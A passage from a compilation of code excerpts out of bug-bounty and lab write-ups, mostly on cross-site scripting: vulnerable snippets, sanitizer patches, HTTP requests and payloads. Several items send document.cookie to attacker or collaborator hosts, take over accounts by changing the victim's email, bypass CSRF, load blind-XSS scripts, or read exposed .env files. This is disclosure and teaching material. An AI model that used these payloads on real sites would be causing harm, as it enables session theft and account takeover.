# make Poc2 endpoint
# http://localhost:8888/poc2?name=%3Cmath%3E%3Cstyle%3E%3Cimg%20src=x%20onerror=alert(1)%3E%3C/style%3E%3Cmath%3E
bin/rails generate controller Poc2 index --skip-routes

cat << EOF > ./app/controllers/poc2_controller.rb
class Poc2Controller < ApplicationController
  def index
    @name = params[:name] || "put your name here"
  end
end
EOF


cat << EOF > ./app/views/poc2/index.html.erb
<h1> Hello <%= sanitize @name, tags: ["math", "style"] %> </h1>
<br>
PoC with a sanitized, reflected parameter 'name' for which 'math' annd 'style' tags are allowed.
<br>
<%= link_to "Go to PoC", "/poc2?name=<math><style><img src=x onerror=alert(1)></style><math>" %>
<br>
<br>
Using: rails-html-sanitizer <%= Rails::Html::Sanitizer::VERSION %>
EOF
```

## 43. CVE-2022-23519
- Source: `telegram writeups (verbatim excerpts)`

```
.PHONY: build
build:
	docker build -t local/railspoc:latest .

.PHONY: run
run:
	docker run -it --rm -p 127.0.0.1:8888:3000 local/railspoc:latest
```

## 44. - **Author/Published (RSS):** Mohammad-Nouri Almohammad / Wed, 28 Oct 2026 06:40:32 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
(() => {
  console.log('XSS proof of execution on Target');
  document.title = 'XSS PoC executed';
  alert('XSS proof of execution');
})();
```

## 45. - **Author/Published (RSS):** Ahmed Mamdouh / Wed, 28 Oct 2026 06:42:33 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
(() => {
  console.log('XSS proof of execution on Target');
  document.title = 'XSS PoC executed';
  alert('XSS proof of execution');
})();
```

## 46. From CSPT to DOM XSS
- Source: `telegram writeups (verbatim excerpts)`

```
fetch(`/api/user/${id}`)
        .then(response => {
            if (!response.ok) throw new Error('User not found');
            return response.json();
        })
        .then(user => {
            displayUser(user);
            loading.classList.add('hidden');
            details.classList.remove('hidden');
        })
        .catch(err => {
            console.error('Error loading user:', err);
            showError();
        });
```

## 47. - **Author/Published (RSS):** redhunter01 / Tue, 06 Oct 2026 01:26:22 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
window.addEventListener("message", function (event) {
    if (
        event.data &&
        event.data.action === "redirect" &&
        event.data.options &&
        event.data.options.link
    ) {
        window.location.href = sanitize(event.data.options.link);
    }
});
```

## 48. - **Author/Published (RSS):** redhunter01 / Tue, 06 Oct 2026 01:26:22 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
fetch("/api/profile", {
    credentials: "include"
});
```

## 49. - **Author/Published (RSS):** redhunter01 / Tue, 06 Oct 2026 01:26:22 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
fetch("/api/account")
fetch("/api/rewards")
fetch("/api/profile")
```

## 50. - **Author/Published (RSS):** redhunter01 / Tue, 06 Oct 2026 01:26:22 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
function safeRedirect(value) {
    const url = new URL(value, window.location.origin);
```

## 51. 3 Cases of DOM XSS in Bug Bounty
- Source: `telegram writeups (verbatim excerpts)`

```
var url = window.location.href;
        var newUrl = 'DjamLanding.aspx';
        var splitString = url.split('?url=');
        if (splitString.length > 1) {
            newUrl = splitString[1];
            window.top.location.href = newUrl;
        }
        else {
            // New Url With NO query string
            alert('NO query string');
        }
        window.top.location.href = newUrl;
```

## 52. 3 Cases of DOM XSS in Bug Bounty
- Source: `telegram writeups (verbatim excerpts)`

```
var getUrlParameter = function getUrlParameter(sParam) {
        var sPageURL =…
```

## 53. Reflected XSS to Account Takeover
- Source: `telegram writeups (verbatim excerpts)`

```
fetch('https://example.com/edit-account/').then(response => response.text()).then(html => {
    // Fetch the nonce from vulnerable endpoint
    var parser = new DOMParser();
    var doc = parser.parseFromString(html, 'text/html');
    var nonce = doc.getElementById('save-account-details-nonce').value;
    console.log(nonce);
    // Change email
    fetch('https://example.com/edit-account/', { 
        method: 'POST',
        // Include Cookies
        credentials: 'include', 
        headers: {
            'Content-Type': 'application/x-www-form-urlencoded',
        },
        body: `first_name=Majix
        &last_name=Majix
        &display_name=Majix
        &email=hacker@mail.com
        &password_current=
        &password_1=
        &password_2=
        &save-account-details-nonce=${nonce}`
    })
    .then(response => {
        if (response.ok) {
            console.log("Done!");
        } else {
            console.log("Something went wrong..");
        }
    });
});
```

## 54. Reflected DOM XSS
- Source: `telegram writeups (verbatim excerpts)`

```
<script src="/resources/js/searchResults.js"></script>
<script>search('search-results')</script>
<section class="blog-header">
    <h1>0 search results for 'M4rdukWasH3re'</h1>
    <hr>
</section>
```

## 55. Reflected DOM XSS
- Source: `telegram writeups (verbatim excerpts)`

```
function search(path) {
    var xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (this.readyState == 4 && this.status == 200) {
            eval('var searchResultsObj = ' + this.responseText);
            displaySearchResults(searchResultsObj);
        }
    };
    xhr.open("GET", path + window.location.search);
    xhr.send();
```

## 56. Reflected DOM XSS
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- "-" is used instead of "+" because "+" is usually URL encoded. -->
M4rdukWasH3re"-alert(1)
```

## 57. Reflected DOM XSS
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- In JavaScript using double forward slashes comments out everything after them -->
<!-- Final payload looks like -->
M4rdukWasH3re\"-alert(1)}//
```

## 58. DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded
- Source: `telegram writeups (verbatim excerpts)`

```
// This executes an AngularJS expression that calls the alert function.
{{$on.constructor('alert(1)')()}}
```

## 59. DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html>
    <head>
        <link href=/resources/labheader/css/academyLabHeader.css rel=stylesheet>
        <link href=/resources/css/labsBlog.css rel=stylesheet>
        <script type="text/javascript" src="/resources/js/angular_1-7-7.js"></script>
        <title>DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded</title>
    </head>
    <body ng-app>
        <script src="/resources/labheader/js/labHeader.js"></script>
        <div id="academyLabHeader">
```

## 60. DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded
- Source: `telegram writeups (verbatim excerpts)`

```
// Original
function test(){
    console.log('Marduk was here.')
}
test();
// Or this would do the same but dynamically!!
let test = Function('console.log("Marduk was here.")')();
```

## 61. Stored XSS into anchor href attribute with double quotes HTML-encoded
- Source: `telegram writeups (verbatim excerpts)`

```
<section class="comment">
    <p>
        <img src="/resources/images/avatarDefault.svg" class="avatar">
        <a id="author" href="javascript:alert(1)">Marduk</a> | 29 December 2023
    </p>
    <p>Marduk was here AGAIN!</p>
    <p></p>
</section>
```

## 62. DOM XSS in jQuery selector sink using a hashchange event
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
    $(window).on('hashchange', function(){
        var post = $('section.blog-list h2:contains(' + decodeURIComponent(window.location.hash.slice(1)) + ')');
        if (post) post.get(0).scrollIntoView();
    });
</script>
```

## 63. DOM XSS in jQuery selector sink using a hashchange event
- Source: `telegram writeups (verbatim excerpts)`

```
//Add /#PAYLOAD to the end
YOUR_LAB_SESSION.web-security-academy.net/#<img src="0" onerror="alert()">
```

## 64. DOM XSS in jQuery anchor href attribute sink using location.search source
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
    $(function() {
        $('#backLink').attr("href", (new URLSearchParams(window.location.search)).get('returnPath'));
    });
</script>
```

## 65. DOM XSS in jQuery anchor href attribute sink using location.search source
- Source: `telegram writeups (verbatim excerpts)`

```
<!--Original URL Ending-->
feedback?returnPath=/
<!--New URL Ending-->
feedback?returnPath=javascript:alert(document.cookie)
```

## 66. DOM XSS in innerHTML sink using source location.search
- Source: `telegram writeups (verbatim excerpts)`

```
<!--Original Payload-->
"><img src=x onerror=alert('MardukWasHere')>
<!--New Payload-->
<img src=x onerror=alert('MardukWasHere')>
```

## 67. DOM XSS in innerHTML sink using source location.search
- Source: `telegram writeups (verbatim excerpts)`

```
<h1>
    <span>0 search results for '</span>
    <span id="searchMessage">
        <img src="x" onerror="alert('MardukWasHere')">
    </span><span>'</span></h1>
<script>
    function doSearchQuery(query) {
        document.getElementById('searchMessage').innerHTML = query;
    }
    var query = (new URLSearchParams(window.location.search)).get('search');
    if(query) {
        doSearchQuery(query);
    }
</script>
<hr>
```

## 68. DOM XSS in document.write sink using source location.search
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
function trackSearch(query) {
    document.write('<img src="/resources/images/tracker.gif?searchTerms=' + query + '">');
}
var query = (new URLSearchParams(window.location.search)).get('search');
if (query) {
    trackSearch(query);
}
</script>
```

## 69. Self-XSS to Stored XSS
- Source: `telegram writeups (verbatim excerpts)`

```
<script type="text/javascript">
d.push({"email":"myemail","username":"INJECTIONHERE"})
</script>
```

## 70. PDF Upload Leading to Stored XSS
- Source: `telegram writeups (verbatim excerpts)`

```
#<https://github.com/kaanatmacaa>
import sys
if sys.version_info[0] < 3:
    raise SystemExit("Use Python 3 (or higher) only")
import io
import bz2
import base64
def create_malpdf1(filename):
    with open(filename, "w") as file:
        file.write('''%PDF-1.7
        1 0 obj
        <</Pages 1 0 R /OpenAction 2 0 R>>
        2 0 obj
        <</S /JavaScript /JS (app.alert(1))
        >> trailer <</Root 1 0 R>>''')
if __name__ == "__main__":
    print("Creating PDF files..")
    create_malpdf1("test.pdf")
    print("Done!")
```

## 71. Cross-Site-Scripting (XSS)
- Source: `telegram writeups (verbatim excerpts)`

```
String userInput = request.getParameter("userInput");
out.println("<p>You entered: " + userInput + "</p>");
```

## 72. Cross-Site-Scripting (XSS)
- Source: `telegram writeups (verbatim excerpts)`

```
String userInput = request.getParameter("userInput");
userInput = org.owasp.esapi.ESAPI.encoder().encodeForHTML(userInput);
out.println("<p>You entered: " + userInput + "</p>");
```

## 73. Cross-Site-Scripting (XSS)
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
fetch('https://attackerdomain.com', {
method: 'POST',
body:document.cookie
});
</script>
```

## 74. Cross-Site-Scripting (XSS)
- Source: `telegram writeups (verbatim excerpts)`

```
"<script>alert(1)</script>"
"<img src='javascript:alert(1)'>"
"><script>alert(1)</script>"
"<svg onload=alert(1)>"
"<script>document.location='http://evil.com/steal.php?'+document.cookie</script>"
"<script>document.write('<img src=x onerror=alert(1)>')</script>"
"<iframe src='javascript:alert(1)'>"
"<a href='javascript:alert(1)'>click me</a>"
"<body onload='alert(1)'>"
"<script>prompt(1, 'xss')</script>"
```

## 75. CRLF Inection at `banfieldassets.com`
- Source: `telegram writeups (verbatim excerpts)`

```
┌──(azab㉿kali)-[~]
└─$ curl -i ███████ 
HTTP/1.1 307 Temporary Redirect
Date: █████ █████████ GMT
Content-Type: text/html
Content-Length: 164
Connection: keep-alive
Server: nginx
Location: ████████
Set-Cookie: CRLF_Injection_By_ze2pac

<html>
<head><title>307 Temporary Redirect</title></head>
<body>
<center><h1>307 Temporary Redirect</h1></center>
<hr><center>nginx</center>
</body>
</html>
```

## 76. Error in  Booking an appointment reveals the full path of the website
- Source: `telegram writeups (verbatim excerpts)`

```
POST /index.php/apps/calendar/appointment/9/book HTTP/1.1
Host: localhost
User-Agent: Mozilla/5.0 (Windows NT 10.0; rv:102.0) Gecko/20100101 Firefox/102.0
Accept: application/json, text/plain, */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Content-Type: application/json
requesttoken: <token>
Content-Length: 138
Origin: http://129.146.173.97
DNT: 1
Connection: close
Cookie:<any valid-cookie>

{"start":1674205200,"end":1674205500,"displayName":"attackerbikram","email":"ohp@gmail.com","description":"","timeZone":"UTC"}
```

## 77. 1988560
- Source: `telegram writeups (verbatim excerpts)`

```
function isSafeHost(uri) {
      var safeHosts = ['█████/', '███/', '████/', '██████████'];
      // Only consider localhost for local testing
      if (window.location.host.includes('localhost')) {
        safeHosts.push('localhost');
      }
      return safeHosts.find((host) => uri.slice(uri.indexOf('://') + 3).startsWith(host));
    }
```

## 78. Reflected XSS protected by very strict CSP, with dangling markup attack (Port Swigger XSS Lab)
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
location = 'https://LAB-ID.web-security-academy.net/my-account?email="></form><form class="login-form" name="change-email-form" action="https://EXPLOIT-SERVER-ID.exploit-server.net/log" method="GET"><button class="button" type="submit">Click me</button>';
</script>
```

## 79. Reflected XSS protected by very strict CSP, with dangling markup attack (Port Swigger XSS Lab)
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
location = 'https://LAB-ID.web-security-academy.net/my-account?email="></form><form class="login-form" name="change-email-form" action="/my-account/change-email" method="POST"><button class="button" type="submit">Click me</button><input required type="hidden" name="email" value="hackllego@hackllego.hack">';
</script>
```

## 80. How To Bypass CSRF Defenses With XSS
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
var req = new XMLHttpRequest();
req.onload = handleResponse;
req.open('get','/my-account',true);
req.send();
function handleResponse() {
    var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
    var changeReq = new XMLHttpRequest();
    changeReq.open('post', '/my-account/change-email', true);
    changeReq.send('csrf='+token+'&email=you-got-hacked@evil.com')
};
</script>
```

## 81. Stored XSS via Profile Name Field
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
fetch("https://axbupi3fxemyv6z76icj5s8dn4tvhm5b.oastify.com/steal?c=" 
+ document.cookie);
</script>
```

## 82. Stored XSS via Profile Name Field
- Source: `telegram writeups (verbatim excerpts)`

```
[ Attacker ]
     |
     | 1. Sends malicious input (e.g. <script>alert('XSS')</script>)
     v
[ Web Application ]
     |
     | 2. Stores the input in the database (without proper filtering)
     v
[ Database ]
     |
     | 3. Malicious data is shown to other users
     v
[ Victim User ]
     |
     | 4. Browser executes the script (XSS)
     v
[ alert('XSS') / Cookie theft / etc. ]
```

## 83. How to hunt for (P1, P2) Blind XSS
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- BXSS.html -->
<script src=https://xss.report/c/username></script>
```

## 84. Hijacking Sessions with IDOR and XSS— @bxmbn
- Source: `telegram writeups (verbatim excerpts)`

```
POST /[redacted]/[redacted].do HTTP/1.1
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/117.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Content-Type: multipart/form-data; boundary=---------------------------25285536543518840322221354714
Content-Length: 761
Origin: [redacted]
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Te: trailers
Connection: close
-----------------------------25285536543518840322221354714
Content-Disposition: form-data; name="njfbRefNo"
R2326400540
-----------------------------25285536543518840322221354714
Content-Disposition: form-data; name="actId"
-----------------------------25285536543518840322221354714
Content-Disposition: form-data; name="maxUploadContentSize"
104857601
-----------------------------25285536543518840322221354714
Content-Disposition: form-data; name="fileUidList"
10006630~!~/isoapps/a/unix/apps/WAS/FileService/files/[redacted]/2023/9/21~!~xss"><svg><set onbegin="d=document,b='`',d['loca'+'tion']='javascript:aler'+'t'+b+domain+b"> .png~!~649159
-----------------------------25285536543518840322221354714--
```

## 85. Hijacking Sessions with IDOR and XSS— @bxmbn
- Source: `telegram writeups (verbatim excerpts)`

```
POST /[redacted]/[redacted].do HTTP/1.1
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/117.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Content-Type: multipart/form-data; boundary=---------------------------25285536543518840322221354714
Content-Length: 761
Origin: [redacted]
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Te: trailers
Connection: close
-----------------------------25285536543518840322221354714
Content-Disposition: form-data; name="njfbRefNo"
R2326400551
-----------------------------25285536543518840322221354714
Content-Disposition: form-data; name="actId"
-----------------------------25285536543518840322221354714
Content-Disposition: form-data; name="maxUploadContentSize"
104857601
-----------------------------25285536543518840322221354714
Content-Disposition: form-data; name="fileUidList"
10006630~!~/[redacted]/a/unix/apps/WAS/FileService/files/[redacted]/2023/9/21~!~xss"><svg><set onbegin="d=document,b='`',d['loca'+'tion']='//bxmbn.com/?'+b+cookie+b"> .png~!~649159
-----------------------------25285536543518840322221354714--
```

## 86. Airbnb — When Bypassing JSON Encoding, XSS Filter, WAF, CSP, and Auditor turns into Eight…
- Source: `telegram writeups (verbatim excerpts)`

```
package
{
    import flash.display.Sprite;
    import flash.external.*;
    import flash.system.System;
    public class XSSProject extends Sprite
    {
        public function XSSProject()
        {
            flash.system.Security.allowDomain("*");
            ExternalInterface.marshallExceptions = true;
            try {
                ExternalInterface.call("0);}catch(e){};alert(document.domain);//");
            } catch(e:Error) {
                trace(e);
            }
        }
    }
}
```

## 87. هل مازلت محتار في الاختلاف بين Reflected XSS و DOM XSS؟ اليوم ستحسم المسألة بكل ثقة
- Source: `telegram writeups (verbatim excerpts)`

```
function trackSearch(query) {
    document.write('<img src="/resources/images/tracker.gif?searchTerms='+query+'">');
}
```

## 88. هل مازلت محتار في الاختلاف بين Reflected XSS و DOM XSS؟ اليوم ستحسم المسألة بكل ثقة
- Source: `telegram writeups (verbatim excerpts)`

```
function trackSearch(query) {
    document.write('<img src="/resources/images/tracker.gif?searchTerms='+query+'">');
}
```

## 89. هل مازلت محتار في الاختلاف بين Reflected XSS و DOM XSS؟ اليوم ستحسم المسألة بكل ثقة
- Source: `telegram writeups (verbatim excerpts)`

```
function trackSearch(query) {
  var img = document.createElement('img');
  img.src = '/resources/images/tracker.gif?searchTerms=' + encodeURIComponent(query);
  document.body.appendChild(img);
}
```

## 90. Cloud Misconfig Bounties: Buckets, Firebase, Secrets
- Source: `telegram writeups (verbatim excerpts)`

```
curl -s http://127.0.0.1:8875/ | head -40
curl -s http://127.0.0.1:8875/secrets/.env.production | head -12
```

## 91. Cloud Misconfig Bounties: Buckets, Firebase, Secrets
- Source: `telegram writeups (verbatim excerpts)`

```
curl -s http://127.0.0.1:8877/.json | python3 -m json.tool | head -30
curl -s http://127.0.0.1:8877/users.json | python3 -m json.tool
```

## 92. Cloud Misconfig Bounties: Buckets, Firebase, Secrets
- Source: `telegram writeups (verbatim excerpts)`

```
curl -s "http://127.0.0.1:8878/public?restype=container&comp=list" | head -25
curl -s http://127.0.0.1:8878/.env | head -10
```

## 93. Bypass
- Source: `telegram writeups (verbatim excerpts)`

```
curl -kv "https://gitlab.com/api/v4/import/github" \
  --request POST \
  --header "content-type: application/json" \
  --header "PRIVATE-TOKEN: $GL_TOKEN" \
  --data '{
    "personal_access_token": "ghp_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
    "repo_id": "523303538",
    "target_namespace": "yvvdwf-group-a",
    "new_name": "xss-on-label-color",
    "github_hostname": "http://51.75.74.52:11211"
}'
```

## 94. Possibility to delete files attached to deck cards of other users
- Source: `telegram writeups (verbatim excerpts)`

```
HTTP/2 200 OK
Server: nginx
Date: Sun, 30 Oct 2022 16:55:09 GMT
Content-Type: application/json; charset=utf-8
Content-Length: 171
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Pragma: no-cache
Cache-Control: no-cache, no-store, must-revalidate
X-Request-Id: xRvBeA7No94R5OvXW2Vt
Content-Security-Policy: default-src 'none';base-uri 'none';manifest-src 'self';frame-ancestors 'none'
Feature-Policy: autoplay 'none';camera 'none';fullscreen 'none';geolocation 'none';microphone 'none';payment 'none'
X-Robots-Tag: none
Referrer-Policy: no-referrer
X-Content-Type-Options: nosniff
X-Xss-Protection: 1; mode=block
X-Robots-Tag: none
X-Download-Options: noopen
X-Permitted-Cross-Domain-Policies: none
Strict-Transport-Security: max-age=31536000; includeSubDomains;

{"cardId":63,"type":"file","data":"poteau-signalisation-1000mm-o-80mm-orange.jpg","lastModified":0,"createdAt":0,"createdBy":null,"deletedAt":0,"extendedData":[],"id":117}
```

## 95. Information Disclosure Leads To User Data Leak
- Source: `telegram writeups (verbatim excerpts)`

```
HTTP/1.1 200 OK
Date: ██████ ███████ GMT
Server: WildFly/10
X-Frame-Options: ████████, ██████, ███, ████████, █████████, ████
Access-Control-Allow-Credentials: âtrueâ, âtrueâ
Access-Control-Expose-Headers: origin, content-type, accept, Authorization,Access-Control-Allow-Origin, origin, content-type, accept, Authorization,Access-Control-Allow-Origin
Access-Control-Allow-Headers: Access-Control-Allow-Headers, Origin,Accept, X-Requested-With, Content-Type, Access-Control-Request-Method,Access-Control-Request-Headers, Authorization, Access-Control-Allow-Methods, Access-Control-Allow-Headers, Origin,Accept, X-Requested-With, Content-Type, Access-Control-Request-Method,Access-Control-Request-Headers, Authorization, Access-Control-Allow-Methods
X-XSS-Protection: 1; mode=block
Referrer-Policy: origin-when-cross-origin
Access-Control-Allow-Origin: *
X-Powered-By: Undertow/1
Content-Type: application/json
Cache-Control: max-age=0, public, no-cache, private, no-store
Expires: ██████████ █████ GMT
Access-Control-Allow-Methods: PUT, GET, POST, DELETE, OPTIONS
X-Content-Type-Options: nosniff
X-Content-Security-Policy: default-src 'self' *█████
Strict-Transport-Security: max-age=631138519; includeSubDomains
Feature-Policy: vibrate *; usermedia *; sync-xhr *
Access-Control-Allow-Methods: PUT, GET, POST, DELETE, OPTIONS
X-Content-Security-Policy: default-src 'self' *██████████
Feature-Policy: vibrate *; usermedia *; sync-xhr *
Connection: close
Content-Length: 295017

{"responseCode":"00","responseDescription":"Successful","firstname":"EXPOSE","lastname":"EXPOSE","othername":"EXPOSE","customerType":"Prepaid","profileImg":"EXPOSE"}
```

## 96. Cross-site scripting via hardcoded front-end watched expression.
- Source: `telegram writeups (verbatim excerpts)`

```
class get_datetime():
    def __init__(self):
        self.img = '<img src=x'+' one'+'rror=alert(1)>'
    def strftime(self, x=None):
        return self.img
```

## 97. Rails
- Source: `telegram writeups (verbatim excerpts)`

```
From f78df36644520c57770132a607cedafeec19d796 Mon Sep 17 00:00:00 2001
From: Dominic Breuker <dominic.breuker@protonmail.com>
Date: Mon, 1 Aug 2022 22:57:10 +0200
Subject: [PATCH] disallow safelist combinations of svg+style or math+style

---
 lib/rails/html/sanitizer.rb | 12 ++++++++++--
 test/sanitizer_test.rb      | 35 ++++++++++++++++++++---------------
 2 files changed, 30 insertions(+), 17 deletions(-)

diff --git a/lib/rails/html/sanitizer.rb b/lib/rails/html/sanitizer.rb
index 97503c8..10cd7c4 100644
--- a/lib/rails/html/sanitizer.rb
+++ b/lib/rails/html/sanitizer.rb
@@ -147,13 +147,21 @@ module Rails
       end
 
       def remove_safelist_tag_combinations(tags)
-        if !loofah_using_html5? && tags.include?("select") && tags.include?("style")
-          warn("WARNING: #{self.class}: removing 'style' from safelist, should not be combined with 'select'")
+        if !loofah_using_html5? && dangerous_safelist?(tags)
+          warn("WARNING: #{self.class}: removing 'style' from safelist, should not be combined with 'select', 'svg' or 'math'")
           tags.delete("style")
         end
         tags
       end
 
+      def dangerous_safelist?(tags)
+        if tags.include?("style")
+          tags.include?("select") || tags.include?("svg") || tags.include?("math")
+        else
+          false
+        end
+      end
+
       def allowed_tags(options)
         if options[:tags]
           remove_safelist_tag_combinations(options[:tags])
diff --git a/test/sanitizer_test.rb b/test/sanitizer_test.rb
index e3ce218..c52eef9 100644
--- a/test/sanitizer_test.rb
+++ b/test/sanitizer_test.rb
@@ -588,22 +588,27 @@ class SanitizersTest < Minitest::Test
   end
 
   def test_disallow_the_dangerous_safelist_combination_of_select_and_style
-    input = "<select><style><script>alert(1)</script></style></select>"
-    tags = ["select", "style"]
-    warning = /WARNING: Rails::Html::SafeListSanitizer: removing 'style' from safelist/
-    sanitized = nil
-    invocation = Proc.new { sanitized = safe_list_sanitize(input, tags: tags) }
-
-    if html5_mode?
-      # if Loofah is using an HTML5 parser,
-      #   then "style" should be removed by the parser as an invalid child of "select"
-      assert_silent(&invocation)
-    else
-      # if Loofah is using an HTML4 parser,
-      #   then SafeListSanitizer should remove "style" from the safelist
-      assert_output(nil, warning, &invocation)
+    tests = {
+      "<select><style><script>alert(1)</script></style></select>" => ["select", "style"],
+      "<svg><style><script>alert(1)</script></style></svg>" => ["svg", "style"],
+      "<math><style><img src=x onerror=alert(1)></style></math>" => ["math", "style"],
+    }
+    tests.each do |input, tags| 
+      warning = /WARNING: Rails::Html::SafeListSanitizer: removing 'style' from safelist/
+      sanitized = nil
+      invocation = Proc.new { sanitized = safe_list_sanitize(input, tags: tags) }
+
+      if html5_mode?
+        # if Loofah is using an HTML5 parser,
+        #   then "style" should be removed by the parser as an invalid child of "select"
+        assert_silent(&invocation)
+      else
+        # if Loofah is using an HTML4 parser,
+        #   then SafeListSanitizer should remove "style" from the safelist
+        assert_output(nil, warning, &invocation)
+      end
+      refute_includes(sanitized, "style")
     end
-    refute_includes(sanitized, "style")
   end
 
 protected
-- 
2.35.1
```

## 98. 1081167
- Source: `telegram writeups (verbatim excerpts)`

```
// From checkout-b0ace6cd81eb816d383ce78462bdcd5cfc3cfef0055b9ff774fd9de732b3d9d2.js
function r(e) {
  "analytics" === e.data.type && ("undefined" == typeof n.calls && (n.calls = []),
  n.calls = n.calls.concat(e.data.calls),
  document.body.dispatchEvent(new CustomEvent("GoogleAnalyticsEvent")))
}
// [snip]
window.addEventListener("message", r)
// [snip]
[{
    key: "executeAdditionalScripts",
    value: function n() {
        var e = t.calls;
        void 0 !== e && (e.forEach(function(e) {
            var t;
            (t = window).ga.apply(t, C(e))
        }),
        t.calls = [])
    }
}]
// From checkout HTML page
document.body.addEventListener("GoogleAnalyticsEvent", function() {
  window.GoogleAnalyticsAdditionalScripts.executeAdditionalScripts()
});
```

## 99. 1081167
- Source: `telegram writeups (verbatim excerpts)`

```
function MyPlugin(tracker, options) {
  // ...
}
ga('provide', 'myplugin', MyPlugin);
```

## 100. 1081167
- Source: `telegram writeups (verbatim excerpts)`

```
window.additionalScripts = function() {
    // JS controlled by the attacker 
};
// [snip]
{
  key: "receiveMessage",
  value: function o(e) {
    if (e.source === window.parent && "checkout_context" === e.data.type) {
      this.origin = e.origin, window.Shopify = e.data.Shopify, window.__st = e.data.__st;
      try {
        window.additionalScripts()
      } catch (t) {
        console.error("User script error: ", t)
      }
    }
  }
}
// [snip]
var t = this;
window.addEventListener("message", function(e) {
  return t.receiveMessage(e)
}, !1)
```

## 101. Content injection in Jira issue title enabling sending arbitrary POST request as victim
- Source: `telegram writeups (verbatim excerpts)`

```
<a 
  href=http:j15.se <--- a site that when visited just throws the user back, saving some chars by omiting slashes
  class=js-feature-highlight <--- the classname to be used as a gadget
  data-dismiss-endpoint='/-/profile/password?_method=put&user%5Bnew_password%5D=12345678&user%5Bpassword_confirmation%5D=12345678'
  ^--- The payload where the POST request will get sent
  >
.</a> <--- close the anchor tag
<style>@import '/api/v4/projects/30205462/jobs/2304158115/artifacts/a.css
  ^--- Unlimited styling to make the website a bulletproof click machine :)
```

## 102. RXSS on
- Source: `telegram writeups (verbatim excerpts)`

```
POST /contact-us/ HTTP/1.1
Host: ███████
Cookie: wire=kh92hb67grih1376an7igoeo39; _ga_877MBKEB9K=GS1.1.1657044258.1.1.1657044351.0; _ga=GA1.2.58467857.1657044259; __atuvc=2%7C27; __atuvs=62c47d237cd3f8d9001; __atrfs=ab/|pos/|tot/|rsi/62c47d0400000000|cfc/|hash/0|rsiq/|fuid/d2cfdda4|rxi/|rsc/addressbar|gen/1|csi/|dr/; _gid=GA1.2.2089900381.1657044260; wires=cqr7lhfhfudpdntime6mevkslt; _gat_gtag_UA_377760_26=1
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:100.0) Gecko/20100101 Firefox/100.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded
Content-Length: 142
Origin: https://██████
Referer: https://████████/contact-us/
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Te: trailers
Connection: close

name="%20onfocus=alert('tmz900')%20autofocus//"&email=test%40gmail.com&phone=1234567895&message=test&submitted=submitted&g-recaptcha-response=
```

## 103. The Curious Case Of MutantBedrog’s Trusted-Types CSP Bypass
- Source: `telegram writeups (verbatim excerpts)`

```
if (!j && typeof trustedTypes !== ‘undefined’) {
                try {
                  var y =
                    ‘\net = () => {\n    var t = Math.round(Date.now() / 1000).toString();\n    var es = “”;\n    for (var i = 0; i < t.length; i++) {\n        var c = t.charCodeAt(i);\n        es += String.fromCharCode(c + 10);\n    }\n    return encodeURIComponent(btoa(es));\n};\ntry {\nif (typeof trustedTypes !== “undefined”) {\nconst rp = trustedTypes.createPolicy(”rp”, {\ncreateScriptURL: (input) => input,\n});\nvar script = document.createElement(”script”);\nscript.src = rp.createScriptURL(\n”https://ab2t.com/v2/banner/pix?id=5d83bs12&aid=ttd006&tid=’ +
                    (window[’_tk’] || 0) +
                    ‘&p=”+et()\n);\nscript.type = “text/javascript”;\nscript.onload = function () {\nscript.parentNode.removeChild(script);\nwindow.parent.postMessage(”distroy”, “*”);\n};\nscript.onerror = function () {\nscript.parentNode.removeChild(script);\nwindow.parent.postMessage(”distroy”, “*”);\n};\ndocument.head.appendChild(script);\n}\n} catch (e) {}’
                  const U = trustedTypes.createPolicy(’rp’, {
                    createHTML: (p) => p,
                  })
                  var D = document.createElement(’iframe’)
                  D.setAttribute(
                    ‘srcdoc’,
                    U.createHTML(’<script>’ + y + ‘</sc’ + ‘ript>’)
                  )
                  D.setAttribute(
                    ‘style’,
                    ‘width: 0; height: 0; border: none; position: absolute; visibility: hidden;’
                  )
```

